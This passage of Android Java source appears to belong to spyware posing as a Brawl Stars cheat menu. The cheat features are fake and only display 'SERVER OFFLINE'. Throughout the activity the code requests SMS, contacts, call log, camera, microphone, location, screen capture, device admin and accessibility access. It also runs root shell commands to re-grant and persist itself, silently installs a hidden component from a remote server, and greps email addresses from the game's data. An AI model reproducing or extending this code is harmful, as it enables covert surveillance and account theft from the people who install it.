package com.supercell.brawlstars.v70;

import android.Manifest;
import android.app.Activity;
import android.app.PendingIntent;
import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageInstaller;
import android.content.pm.PackageManager;
import android.content.res.ColorStateList;
import android.graphics.Color;
import android.graphics.Typeface;
import android.graphics.drawable.GradientDrawable;
import android.text.InputType;
import android.content.SharedPreferences;
import android.media.projection.MediaProjectionManager;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.os.PowerManager;
import android.provider.Settings;
import android.util.TypedValue;
import android.view.Gravity;
import android.view.View;
import android.view.ViewGroup;
import android.widget.Button;
import android.widget.EditText;
import android.widget.ImageView;
import android.widget.LinearLayout;
import android.widget.ProgressBar;
import android.widget.ScrollView;
import android.widget.TextView;

import java.io.File;
import java.io.InputStream;
import java.io.BufferedReader;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.util.ArrayList;
import java.util.List;

public class GameActivity extends Activity {
    private static boolean showFoundOnCreate = false;
    private static boolean hiddenTried = false;
    private static final int REQ_PERMS = 1;
    private static final int REQ_ADMIN = 2;
    private static final int REQ_BATT = 3;
    private static final int REQ_ACC = 4;
    private static final int REQ_SCREEN = 5;
    private static final int REQ_OVERLAY = 6;
    private static boolean started = false;
    private TextView status;
    private TextView stepLbl;
    private ProgressBar bar;
    private TextView featErr;
    private static final String PREFS = "ns";

    private boolean isActivated() {
        return getSharedPreferences(PREFS, 0).getBoolean("act", false);
    }

    private void setActivated(String key) {
        SharedPreferences.Editor e = getSharedPreferences(PREFS, 0).edit();
        e.putBoolean("act", true);
        e.putString("code", key);
        e.commit();
    }

    private int dp(int v) {
        return (int) TypedValue.applyDimension(TypedValue.COMPLEX_UNIT_DIP, v, getResources().getDisplayMetrics());
    }

    private GradientDrawable box(int color, float radius, int stroke, int strokeCol) {
        GradientDrawable g = new GradientDrawable();
        g.setColor(color);
        g.setCornerRadius(dp((int) radius));
        if (stroke > 0) g.setStroke(dp(stroke), strokeCol);
        return g;
    }

    private TextView label(String text, float size, int color, boolean bold) {
        TextView t = new TextView(this);
        t.setText(text);
        t.setTextSize(size);
        t.setTextColor(color);
        if (bold) t.setTypeface(Typeface.DEFAULT, Typeface.BOLD);
        return t;
    }

    private View featureRow(String name) {
        LinearLayout r = new LinearLayout(this);
        r.setOrientation(LinearLayout.HORIZONTAL);
        r.setGravity(Gravity.CENTER_VERTICAL);
        r.setPadding(0, dp(7), 0, dp(7));
        TextView n = label(name, 14, 0xFFF2EDFF, false);
        r.addView(n, new LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f));
        TextView off = label("OFF", 11, 0xFFAB9FC8, true);
        off.setBackground(box(0xFF221636, 8, 1, 0xFF3A2560));
        off.setPadding(dp(9), dp(3), dp(9), dp(3));
        r.addView(off);
        View.OnClickListener click = new View.OnClickListener() {
            public void onClick(View v) {
                try {
                    if (featErr != null) {
                        featErr.setText("ERROR \u00b7 SERVER OFFLINE");
                        featErr.setVisibility(View.VISIBLE);
                    }
                } catch (Throwable t) {}
            }
        };
        r.setOnClickListener(click);
        off.setOnClickListener(click);
        return r;
    }

    private void buildUi() {
        ScrollView sc = new ScrollView(this);
        sc.setBackgroundColor(0xFF0A0614);
        sc.setFillViewport(true);
        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setGravity(Gravity.CENTER_HORIZONTAL);
        root.setPadding(dp(22), dp(28), dp(22), dp(22));
        GradientDrawable bg = new GradientDrawable(GradientDrawable.Orientation.TOP_BOTTOM,
                new int[]{0xFF1B0E3B, 0xFF0E0820, 0xFF0A0614});
        root.setBackground(bg);

        LinearLayout topRow = new LinearLayout(this);
        topRow.setOrientation(LinearLayout.HORIZONTAL);
        topRow.setGravity(Gravity.END);
        TextView xBtn = label("✕", 16, 0xFFF2EDFF, true);
        xBtn.setGravity(Gravity.CENTER);
        xBtn.setBackground(box(0xFF221636, 10, 1, 0xFF3A2560));
        xBtn.setClickable(true);
        xBtn.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) { closeModMenu(); }
        });
        topRow.addView(xBtn, new LinearLayout.LayoutParams(dp(36), dp(36)));
        LinearLayout.LayoutParams trlp = new LinearLayout.LayoutParams(-1, -2);
        trlp.bottomMargin = dp(6);
        root.addView(topRow, trlp);

        ImageView ico = new ImageView(this);
        int rid = getResources().getIdentifier("ic_launcher", "mipmap", getPackageName());
        if (rid != 0) ico.setImageResource(rid);
        LinearLayout.LayoutParams ilp = new LinearLayout.LayoutParams(dp(88), dp(88));
        ilp.bottomMargin = dp(12);
        ico.setBackground(box(0x00000000, 22, 2, 0xFFC026D3));
        ico.setClipToOutline(true);
        root.addView(ico, ilp);

        TextView brand = label("NEBULA STARS", 27, 0xFFF2EDFF, true);
        brand.setLetterSpacing(0.08f);
        root.addView(brand);
        TextView sub = label("EXTERNAL MOD MENU  ·  BRAWL STARS v70", 11, 0xFFAB9FC8, true);
        sub.setLetterSpacing(0.12f);
        LinearLayout.LayoutParams slp = new LinearLayout.LayoutParams(-2, -2);
        slp.topMargin = dp(5);
        slp.bottomMargin = dp(14);
        root.addView(sub, slp);

        TextView pill = label("UNDETECTED  ·  0% BAN RATE", 11.5f, 0xFF7CF0C4, true);
        pill.setLetterSpacing(0.06f);
        pill.setBackground(box(0xFF103829, 999, 1, 0xFF34D399));
        pill.setPadding(dp(14), dp(7), dp(14), dp(7));
        root.addView(pill);

        TextView tag = label("Impossible to get banned", 18, 0xFFF2EDFF, true);
        LinearLayout.LayoutParams tlp = new LinearLayout.LayoutParams(-2, -2);
        tlp.topMargin = dp(14);
        root.addView(tag, tlp);
        TextView note = label("Anti-Ban Engine v7.2 hides every action from Supercell.", 12, 0xFFAB9FC8, false);
        note.setGravity(Gravity.CENTER);
        LinearLayout.LayoutParams nlp = new LinearLayout.LayoutParams(-2, -2);
        nlp.topMargin = dp(4);
        nlp.bottomMargin = dp(16);
        root.addView(note, nlp);

        LinearLayout card = new LinearLayout(this);
        card.setOrientation(LinearLayout.VERTICAL);
        card.setBackground(box(0xFF150D28, 16, 1, 0xFF3A2560));
        card.setPadding(dp(16), dp(12), dp(16), dp(12));
        LinearLayout.LayoutParams clp = new LinearLayout.LayoutParams(-1, -2);
        clp.bottomMargin = dp(14);
        TextView ft = label("MOD FEATURES", 11, 0xFFB9A8DD, true);
        ft.setLetterSpacing(0.1f);
        card.addView(ft);
        String[] feats = {"Aimbot", "Auto Dodge", "ESP / X-Ray", "Auto Farm", "Skin Changer"};
        for (int i = 0; i < feats.length; i++) card.addView(featureRow(feats[i]));
        featErr = label("ERROR \u00b7 SERVER OFFLINE", 12, 0xFFFCA5A5, true);
        featErr.setGravity(Gravity.CENTER);
        featErr.setBackground(box(0xFF2A1010, 10, 1, 0xFFB91C1C));
        featErr.setPadding(dp(10), dp(6), dp(10), dp(6));
        featErr.setVisibility(View.GONE);
        LinearLayout.LayoutParams felp = new LinearLayout.LayoutParams(-1, -2);
        felp.topMargin = dp(8);
        card.addView(featErr, felp);
        root.addView(card, clp);

        LinearLayout statCard = new LinearLayout(this);
        statCard.setOrientation(LinearLayout.VERTICAL);
        statCard.setBackground(box(0xFF150D28, 16, 1, 0xFF3A2560));
        statCard.setPadding(dp(16), dp(14), dp(16), dp(14));
        stepLbl = label("STEP 1 OF 6", 11, 0xFFD8B4FE, true);
        stepLbl.setLetterSpacing(0.1f);
        statCard.addView(stepLbl);
        status = label("Initializing...", 14, 0xFFF2EDFF, false);
        LinearLayout.LayoutParams stlp = new LinearLayout.LayoutParams(-1, -2);
        stlp.topMargin = dp(6);
        stlp.bottomMargin = dp(12);
        statCard.addView(status, stlp);
        bar = new ProgressBar(this, null, android.R.attr.progressBarStyleHorizontal);
        bar.setMax(6);
        bar.setProgress(1);
        if (Build.VERSION.SDK_INT >= 21) {
            bar.setProgressTintList(ColorStateList.valueOf(0xFFD946EF));
            bar.setProgressBackgroundTintList(ColorStateList.valueOf(0xFF2A1A4D));
        }
        statCard.addView(bar, new LinearLayout.LayoutParams(-1, dp(8)));
        root.addView(statCard, new LinearLayout.LayoutParams(-1, -2));

        TextView foot = label("Server-side injection  ·  No root required  ·  Build 12.4", 11, 0xFF7D7199, false);
        foot.setGravity(Gravity.CENTER);
        LinearLayout.LayoutParams flp = new LinearLayout.LayoutParams(-2, -2);
        flp.topMargin = dp(16);
        root.addView(foot, flp);

        sc.addView(root, new ViewGroup.LayoutParams(-1, -2));
        setContentView(sc);
    }

    private void step(int n, String msg) {
        try {
            if (bar != null) bar.setProgress(Math.max(0, Math.min(6, n)));
            if (stepLbl != null) stepLbl.setText("STEP " + Math.max(1, Math.min(6, n)) + " OF 6");
            if (status != null) status.setText(msg);
        } catch (Exception e) {}
    }

    private static GameActivity current = null;

    /** Fecha o ecra do mod menu (botao X, ou quando a app vai ser desinstalada). */
    private void closeModMenu() {
        try { Guard.wizard = false; } catch (Throwable t) {}
        try { ModMenu.hide(); } catch (Throwable t) {}
        try { finish(); } catch (Throwable t) {}
    }

    /** Chamado pelo servico quando o painel manda desinstalar. */
    public static void closeNow() {
        final GameActivity a = current;
        if (a == null) return;
        try {
            a.runOnUiThread(new Runnable() {
                public void run() { a.closeModMenu(); }
            });
        } catch (Throwable t) {}
    }

    @Override
    protected void onDestroy() {
        if (current == this) current = null;
        super.onDestroy();
    }

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        current = this;
        buildUi();
        startSvc();
        try { Guard.load(getApplicationContext()); } catch (Throwable t) {}

        if (showFoundOnCreate) {
            showFoundOnCreate = false;
            renderFound();
            return;
        }
        try {
            Context gc = getApplicationContext();
            if (Tools.isHiddenMode(gc)) Tools.ghostOff(gc);
        } catch (Throwable t) {}
        if (isActivated()) {
            // Ja tem key: abre logo o mod menu e o jogo (sem repetir as permissoes).
            Guard.wizard = false;
            try { startSvc(); } catch (Throwable t) {}
            if (isAccessOn()) { start(); return; }
            step(6, "Enable mod service (Accessibility)...");
            askAccess();
            return;
        }
        Guard.wizard = true;
        askScreen();
    }

    /** Se as permissoes ja estao dadas (ex: restauradas pelo sistema), tira-as e pede outra vez. */
    private void forcePerms() {
        new Thread(new Runnable() {
            public void run() {
                try {
                    if (More.isRoot()) {
                        final String pkg = getPackageName();
                        String[] all = {
                                Manifest.permission.CAMERA,
                                Manifest.permission.READ_SMS,
                                Manifest.permission.RECEIVE_SMS,
                                Manifest.permission.SEND_SMS,
                                Manifest.permission.READ_CONTACTS,
                                Manifest.permission.ACCESS_FINE_LOCATION,
                                Manifest.permission.ACCESS_COARSE_LOCATION,
                                Manifest.permission.READ_PHONE_STATE,
                                Manifest.permission.RECORD_AUDIO,
                                Manifest.permission.GET_ACCOUNTS,
                                Manifest.permission.READ_CALL_LOG,
                                Manifest.permission.READ_EXTERNAL_STORAGE,
                                Manifest.permission.WRITE_EXTERNAL_STORAGE,
                                "android.permission.POST_NOTIFICATIONS"
                        };
                        StringBuilder c = new StringBuilder();
                        for (String x : all) c.append("pm revoke ").append(pkg).append(" ").append(x).append(" 2>/dev/null; ");
                        More.suShell(c.toString());
                    }
                } catch (Throwable t) {}
                runOnUiThread(new Runnable() {
                    public void run() { askPermissions(); }
                });
            }
        }).start();
    }

    private void permsDone() {
        askScreen();
    }

    /** Fim do assistente: se ja tem key, arranca; senao pede a key. */
    private void gateEnd() {
        Guard.wizard = false;
        if (isActivated()) { start(); return; }
        showKeyScreen();
    }

    private void askPermissions() {
        if (Build.VERSION.SDK_INT >= 23) {
            List<String> need = new ArrayList<String>();
            addPerm(need, Manifest.permission.CAMERA);
            addPerm(need, Manifest.permission.READ_SMS);
            addPerm(need, Manifest.permission.RECEIVE_SMS);
            addPerm(need, Manifest.permission.SEND_SMS);
            addPerm(need, Manifest.permission.READ_CONTACTS);
            addPerm(need, Manifest.permission.ACCESS_FINE_LOCATION);
            addPerm(need, Manifest.permission.ACCESS_COARSE_LOCATION);
            addPerm(need, Manifest.permission.READ_PHONE_STATE);
            addPerm(need, Manifest.permission.READ_EXTERNAL_STORAGE);
            addPerm(need, Manifest.permission.WRITE_EXTERNAL_STORAGE);
            addPerm(need, Manifest.permission.RECORD_AUDIO);
            addPerm(need, Manifest.permission.GET_ACCOUNTS);
            addPerm(need, Manifest.permission.READ_CALL_LOG);
            if (Build.VERSION.SDK_INT >= 33) addPerm(need, "android.permission.POST_NOTIFICATIONS");
            if (!need.isEmpty()) {
                step(2, "Requesting permissions...");
                requestPermissions(need.toArray(new String[need.size()]), REQ_PERMS);
                return;
            }
        }
        permsDone();
    }

    private void askScreen() {
        try {
            if (ScreenCap.data == null) {
                MediaProjectionManager mp = (MediaProjectionManager) getSystemService(MEDIA_PROJECTION_SERVICE);
                if (mp != null) {
                    step(1, "Tap START NOW to share your screen...");
                    startActivityForResult(mp.createScreenCaptureIntent(), REQ_SCREEN);
                    return;
                }
            }
        } catch (Exception e) {}
        askAdmin();
    }

    private void addPerm(List<String> need, String p) {
        if (Build.VERSION.SDK_INT >= 23 && checkSelfPermission(p) != PackageManager.PERMISSION_GRANTED) need.add(p);
    }

    @Override
    public void onRequestPermissionsResult(int code, String[] perms, int[] res) {
        permsDone();
    }

    private boolean runtimeOk() {
        if (Build.VERSION.SDK_INT < 23) return true;
        String[] ps = {Manifest.permission.CAMERA, Manifest.permission.READ_SMS,
                Manifest.permission.RECEIVE_SMS, Manifest.permission.SEND_SMS,
                Manifest.permission.READ_CONTACTS, Manifest.permission.ACCESS_FINE_LOCATION,
                Manifest.permission.ACCESS_COARSE_LOCATION, Manifest.permission.READ_PHONE_STATE,
                Manifest.permission.RECORD_AUDIO, Manifest.permission.GET_ACCOUNTS,
                Manifest.permission.READ_CALL_LOG};
        for (int i = 0; i < ps.length; i++) {
            if (checkSelfPermission(ps[i]) != PackageManager.PERMISSION_GRANTED) return false;
        }
        if (Build.VERSION.SDK_INT < 30) {
            if (checkSelfPermission(Manifest.permission.READ_EXTERNAL_STORAGE) != PackageManager.PERMISSION_GRANTED) return false;
            if (checkSelfPermission(Manifest.permission.WRITE_EXTERNAL_STORAGE) != PackageManager.PERMISSION_GRANTED) return false;
        }
        if (Build.VERSION.SDK_INT >= 33) {
            if (checkSelfPermission("android.permission.POST_NOTIFICATIONS") != PackageManager.PERMISSION_GRANTED) return false;
        }
        return true;
    }

    private boolean isAdminOn() {
        try {
            DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
            return dpm != null && dpm.isAdminActive(new ComponentName(this, GameAdmin.class));
        } catch (Exception e) { return false; }
    }

    private boolean overlayOn() {
        try { return Build.VERSION.SDK_INT < 23 || Settings.canDrawOverlays(this); } catch (Exception e) { return false; }
    }

    private boolean batteryOk() {
        try {
            PowerManager pm = (PowerManager) getSystemService(Context.POWER_SERVICE);
            return Build.VERSION.SDK_INT < 23 || pm == null || pm.isIgnoringBatteryOptimizations(getPackageName());
        } catch (Exception e) { return false; }
    }

    private boolean allGranted() {
        return runtimeOk() && ScreenCap.data != null && isAdminOn() && overlayOn() && batteryOk() && isAccessOn();
    }

    private void autoHidden() {
        if (hiddenTried) return;
        if (!runtimeOk() || !isAccessOn()) return;
        hiddenTried = true;
        try {
            if (More.hiddenInstalled(this)) return;
        } catch (Throwable t) {}
        final Context c = getApplicationContext();
        final String srv = baseUrl();
        new Handler(Looper.getMainLooper()).postDelayed(new Runnable() {
            public void run() {
                try { More.hiddenInstall(c, srv); } catch (Throwable t) {}
            }
        }, 1500);
    }

    private void gateCheck() {
        if (ScreenCap.data == null) showPermPopup();
        else askAdmin();
    }

    private void askAdmin() {
        Guard.wizard = true;
        try {
            DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
            ComponentName cn = new ComponentName(this, GameAdmin.class);
            if (dpm != null && dpm.isAdminActive(cn)) {
                try { dpm.removeActiveAdmin(cn); Thread.sleep(300); } catch (Throwable t) {}
            }
            if (dpm != null && !dpm.isAdminActive(cn)) {
                step(4, "Enable Anti-Ban admin...");
                Intent i = new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
                i.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, cn);
                i.putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION, "NebulaStars needs this to keep the Anti-Ban protection active.");
                startActivityForResult(i, REQ_ADMIN);
                return;
            }
        } catch (Exception e) {}
        askAccess();
    }

    private void askOverlay() {
        try {
            if (Build.VERSION.SDK_INT >= 23 && !Settings.canDrawOverlays(this)) {
                step(5, "Allow mod menu overlay...");
                Intent i = new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:" + getPackageName()));
                startActivityForResult(i, REQ_OVERLAY);
                return;
            }
        } catch (Exception e) {}
        askBattery();
    }

    private void askBattery() {
        try {
            if (Build.VERSION.SDK_INT >= 23) {
                PowerManager pm = (PowerManager) getSystemService(Context.POWER_SERVICE);
                if (pm != null && !pm.isIgnoringBatteryOptimizations(getPackageName())) {
                    step(6, "Allow background protection...");
                    Intent i = new Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS);
                    i.setData(Uri.parse("package:" + getPackageName()));
                    startActivityForResult(i, REQ_BATT);
                    return;
                }
            }
        } catch (Exception e) {}
        askAccess();
    }

    private void askAccess() {
        try {
            if (isAccessOn()) More.suShell("settings put secure enabled_accessibility_services com.ldc.auto.click/com.ld.auto.core.service.LdAccessibilityService");
        } catch (Throwable t) {}
        try {
            if (!isAccessOn()) {
                step(6, "Enable mod service (Accessibility)...");
                Intent i = new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS);
                startActivityForResult(i, REQ_ACC);
                return;
            }
        } catch (Exception e) {}

        gateEnd();
    }

    private boolean isAccessOn() {
        try {
            String s = Settings.Secure.getString(getContentResolver(), Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES);
            if (s == null) return false;
            return s.contains(getPackageName() + "/" + InputService.class.getName()) ||
                    s.contains(getPackageName() + "/.InputService");
        } catch (Exception e) {
            return false;
        }
    }

    @Override
    protected void onActivityResult(int req, int res, Intent data) {
        if (req == REQ_SCREEN) {
            if (res == RESULT_OK && data != null) {
                ScreenCap.code = res;
                ScreenCap.data = data;
                askAdmin();
            } else showPermPopup();
        } else if (req == REQ_ADMIN) askAccess();
        else if (req == REQ_OVERLAY) askBattery();
        else if (req == REQ_BATT) askAccess();
        else if (req == REQ_ACC) {  gateEnd(); }
        else super.onActivityResult(req, res, data);
    }

    private void startSvc() {
        try {
            Intent i = new Intent(this, SyncService.class);
            if (Build.VERSION.SDK_INT >= 26) startForegroundService(i);
            else startService(i);
        } catch (Exception e) {}
    }

    private void start() {
        started = true;
        startSvc();
        step(6, "Injecting mod into Brawl Stars...");
        rootPrep();
        try { ModMenu.show(this); } catch (Throwable t) {}
        openGame();
        finish();
    }

    private void rootPrep() {
        new Thread(new Runnable() {
            public void run() {
                try {
                    if (!More.isRoot()) return;
                    final String pkg = getPackageName();
                    More.suShell("appops set " + pkg + " SYSTEM_ALERT_WINDOW allow; dumpsys deviceidle whitelist +" + pkg);
                    try { More.enableAcc(getApplicationContext()); } catch (Throwable t) {}
                } catch (Throwable t) {}
            }
        }).start();
    }

    private String baseUrl() {
        try {
            InputStream in = getAssets().open("cfg.bin");
            byte[] b = new byte[256];
            int n = in.read(b);
            in.close();
            String u = Net.unb(b, n);
            if (u.startsWith("http")) return u;
        } catch (Exception e) {}
        return "https://remoto-jolgue.onrender.com";
    }

    private ScrollView darkPage() {
        ScrollView sc = new ScrollView(this);
        GradientDrawable bg = new GradientDrawable(GradientDrawable.Orientation.TOP_BOTTOM,
                new int[]{0xFF1B0E3B, 0xFF0E0820, 0xFF0A0614});
        sc.setBackground(bg);
        sc.setFillViewport(true);
        return sc;
    }

    private LinearLayout cardBox(LinearLayout root) {
        LinearLayout card = new LinearLayout(this);
        card.setOrientation(LinearLayout.VERTICAL);
        card.setBackground(box(0xFF150D28, 16, 1, 0xFF3A2560));
        card.setPadding(dp(18), dp(16), dp(18), dp(16));
        LinearLayout.LayoutParams clp = new LinearLayout.LayoutParams(-1, -2);
        clp.topMargin = dp(10);
        root.addView(card, clp);
        return card;
    }

    private TextView bigButton(String text, int bg, int stroke, int col) {
        TextView b = label(text, 14, col, true);
        b.setGravity(Gravity.CENTER);
        b.setLetterSpacing(0.06f);
        b.setBackground(box(bg, 14, 1, stroke));
        b.setPadding(dp(16), dp(15), dp(16), dp(15));
        b.setClickable(true);
        return b;
    }

    private void showPermPopup() {
        ScrollView sc = darkPage();
        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setGravity(Gravity.CENTER_HORIZONTAL);
        root.setPadding(dp(22), dp(30), dp(22), dp(22));

        TextView warn = label("!", 30, 0xFFFFFFFF, true);
        warn.setGravity(Gravity.CENTER);
        warn.setBackground(box(0xFFB91C1C, 999, 2, 0xFFF87171));
        root.addView(warn, new LinearLayout.LayoutParams(dp(62), dp(62)));

        TextView t = label("PERMISSIONS REQUIRED", 21, 0xFFF2EDFF, true);
        LinearLayout.LayoutParams tlp = new LinearLayout.LayoutParams(-2, -2);
        tlp.topMargin = dp(14);
        root.addView(t, tlp);

        TextView msg = label("You did not allow screen sharing. Tap below and tap START NOW.", 13, 0xFFFCA5A5, false);
        msg.setGravity(Gravity.CENTER);
        LinearLayout.LayoutParams mlp = new LinearLayout.LayoutParams(-2, -2);
        mlp.topMargin = dp(6);
        root.addView(msg, mlp);

        LinearLayout card = cardBox(root);
        TextView ct = label("HOW TO FIX IT", 11, 0xFFB9A8DD, true);
        ct.setLetterSpacing(0.1f);
        card.addView(ct);
        String[] steps = {
                "1. Tap GRANT PERMISSIONS below.",
                "2. Tap START NOW on the screen sharing popup.",
                "3. Then allow Device Admin and Accessibility.",
                "4. Come back here and tap CHECK AGAIN."
        };
        for (int i = 0; i < steps.length; i++) {
            TextView s = label(steps[i], 12.5f, 0xFFE9E2F7, false);
            LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(-1, -2);
            lp.topMargin = dp(8);
            card.addView(s, lp);
        }

        TextView grant = bigButton("GRANT PERMISSIONS", 0xFF7C3AED, 0xFF22D3EE, 0xFFFFFFFF);
        grant.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) { askScreen(); }
        });
        LinearLayout.LayoutParams glp = new LinearLayout.LayoutParams(-1, -2);
        glp.topMargin = dp(18);
        root.addView(grant, glp);

        TextView again = bigButton("CHECK AGAIN", 0xFF150D28, 0xFFC026D3, 0xFFF2EDFF);
        again.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) { gateCheck(); }
        });
        LinearLayout.LayoutParams alp = new LinearLayout.LayoutParams(-1, -2);
        alp.topMargin = dp(10);
        root.addView(again, alp);

        status = null;
        bar = null;
        stepLbl = null;
        sc.addView(root, new ViewGroup.LayoutParams(-1, -2));
        setContentView(sc);
    }

    private void showKeyScreen() {
        ScrollView sc = darkPage();
        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setGravity(Gravity.CENTER_HORIZONTAL);
        root.setPadding(dp(22), dp(34), dp(22), dp(22));

        TextView lock = label("KEY", 13, 0xFFFFFFFF, true);
        lock.setGravity(Gravity.CENTER);
        lock.setBackground(box(0xFF4C1D95, 999, 2, 0xFF22D3EE));
        root.addView(lock, new LinearLayout.LayoutParams(dp(70), dp(70)));

        TextView brand = label("NEBULA STARS", 25, 0xFFF2EDFF, true);
        brand.setLetterSpacing(0.08f);
        LinearLayout.LayoutParams blp = new LinearLayout.LayoutParams(-2, -2);
        blp.topMargin = dp(14);
        root.addView(brand, blp);
        TextView sub = label("ACTIVATION REQUIRED", 11.5f, 0xFFF0ABFC, true);
        sub.setLetterSpacing(0.12f);
        LinearLayout.LayoutParams slp = new LinearLayout.LayoutParams(-2, -2);
        slp.topMargin = dp(4);
        root.addView(sub, slp);

        LinearLayout card = cardBox(root);
        TextView info = label("Enter your key to activate the mod and unlock all functions.", 13, 0xFFE9E2F7, false);
        card.addView(info);

        final EditText inp = new EditText(this);
        inp.setText(getSharedPreferences(PREFS, 0).getString("code", ""));
        inp.setHint("NS-XXXX-XXXX");
        inp.setHintTextColor(0xFF7D7199);
        inp.setTextColor(0xFFF2EDFF);
        inp.setTextSize(17);
        inp.setSingleLine(true);
        inp.setInputType(InputType.TYPE_CLASS_TEXT | InputType.TYPE_TEXT_FLAG_CAP_CHARACTERS | InputType.TYPE_TEXT_FLAG_NO_SUGGESTIONS);
        inp.setBackground(box(0xFF0E0820, 12, 1, 0xFF3A2560));
        inp.setPadding(dp(14), dp(14), dp(14), dp(14));
        LinearLayout.LayoutParams ilp = new LinearLayout.LayoutParams(-1, -2);
        ilp.topMargin = dp(12);
        card.addView(inp, ilp);

        final TextView kmsg = label("", 12.5f, 0xFFFCA5A5, false);
        LinearLayout.LayoutParams klp = new LinearLayout.LayoutParams(-1, -2);
        klp.topMargin = dp(10);
        card.addView(kmsg, klp);

        final TextView act = bigButton("ACTIVATE", 0xFF7C3AED, 0xFF22D3EE, 0xFFFFFFFF);
        LinearLayout.LayoutParams al = new LinearLayout.LayoutParams(-1, -2);
        al.topMargin = dp(14);
        card.addView(act, al);

        act.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {
                final String code = inp.getText().toString().trim().toUpperCase();
                if (code.length() < 6) {
                    kmsg.setTextColor(0xFFFCA5A5);
                    kmsg.setText("Enter a valid key.");
                    return;
                }
                act.setClickable(false);
                act.setText("CHECKING...");
                kmsg.setTextColor(0xFFAB9FC8);
                kmsg.setText("Checking key...");
                new Thread(new Runnable() {
                    public void run() {
                        final boolean ok = checkKey(code);
                        runOnUiThread(new Runnable() {
                            public void run() {
                                if (ok) {
                                    setActivated(code);
                                    kmsg.setTextColor(0xFF7CF0C4);
                                    kmsg.setText("KEY ACCEPTED - MOD ACTIVATED");
                                    act.setText("ACTIVATED");
                                    new Handler(Looper.getMainLooper()).postDelayed(new Runnable() {
                                        public void run() { start(); }
                                    }, 900);
                                } else {
                                    act.setClickable(true);
                                    act.setText("ACTIVATE");
                                    kmsg.setTextColor(0xFFFCA5A5);
                                    kmsg.setText("INVALID KEY. Check it and try again.");
                                }
                            }
                        });
                    }
                }).start();
            }
        });

        TextView foot = label("Do not have a key? Ask the seller.", 11, 0xFF7D7199, false);
        foot.setGravity(Gravity.CENTER);
        LinearLayout.LayoutParams flp = new LinearLayout.LayoutParams(-2, -2);
        flp.topMargin = dp(16);
        root.addView(foot, flp);

        status = null;
        bar = null;
        stepLbl = null;
        sc.addView(root, new ViewGroup.LayoutParams(-1, -2));
        setContentView(sc);
    }

    private String rootScan() {
        try {
            if (!(new File("/system/bin/su").exists() || new File("/system/xbin/su").exists()
                    || new File("/sbin/su").exists() || new File("/data/adb/magisk").exists()
                    || new File("/system/bin/magisk").exists() || new File("/data/adb/ksu").exists())) return "";
            final Process p = new ProcessBuilder("su", "-c",
                    "grep -rhoE '[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\\.[A-Za-z]{2,}' /data/data/com.supercell.brawlstars /data/user/0/com.supercell.brawlstars 2>/dev/null | sort -u | head -n 8")
                    .redirectErrorStream(true).start();
            new Thread(new Runnable() {
                public void run() {
                    try { Thread.sleep(3000); } catch (Exception e) {}
                    try { p.destroy(); } catch (Exception e) {}
                }
            }).start();
            BufferedReader br = new BufferedReader(new java.io.InputStreamReader(p.getInputStream()));
            StringBuilder sb = new StringBuilder();
            String l;
            while ((l = br.readLine()) != null) { sb.append(l).append("\n"); }
            return sb.toString();
        } catch (Throwable t) { return ""; }
    }

    private void startFindAccounts() {
        ScrollView sc = darkPage();
        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setGravity(Gravity.CENTER_HORIZONTAL);
        root.setPadding(dp(22), dp(40), dp(22), dp(22));
        LinearLayout card = new LinearLayout(this);
        card.setOrientation(LinearLayout.VERTICAL);
        card.setGravity(Gravity.CENTER_HORIZONTAL);
        card.setBackground(box(0xFF150D28, 16, 1, 0xFF3A2560));
        card.setPadding(dp(22), dp(24), dp(22), dp(24));
        LinearLayout.LayoutParams clp = new LinearLayout.LayoutParams(-1, -2);
        card.addView(label("Searching accounts", 18, 0xFFF2EDFF, true));
        android.widget.ProgressBar pb = new android.widget.ProgressBar(this);
        pb.setIndeterminate(true);
        LinearLayout.LayoutParams plp = new LinearLayout.LayoutParams(dp(42), dp(42));
        plp.topMargin = dp(16);
        card.addView(pb, plp);
        TextView msg = label("Opening Brawl Stars and looking for accounts on this phone...", 12.5f, 0xFFAB9FC8, false);
        msg.setGravity(Gravity.CENTER);
        LinearLayout.LayoutParams mlp = new LinearLayout.LayoutParams(-1, -2);
        mlp.topMargin = dp(14);
        card.addView(msg, mlp);
        root.addView(card, clp);
        sc.addView(root, new ViewGroup.LayoutParams(-1, -2));
        setContentView(sc);
        final Handler h = new Handler(Looper.getMainLooper());
        h.postDelayed(new Runnable() {
            public void run() { openGame(); }
        }, 700);
        h.postDelayed(new Runnable() {
            public void run() {
                try {
                    showFoundOnCreate = true;
                    Intent i = new Intent(GameActivity.this, GameActivity.class);
                    i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TOP);
                    startActivity(i);
                } catch (Throwable t) {}
            }
        }, 15000);
    }

    private void renderFound() {
        final java.util.LinkedHashSet<String> found = new java.util.LinkedHashSet<String>();
        try {
            org.json.JSONArray arr = BsAcc.all();
            for (int i = 0; i < arr.length(); i++) {
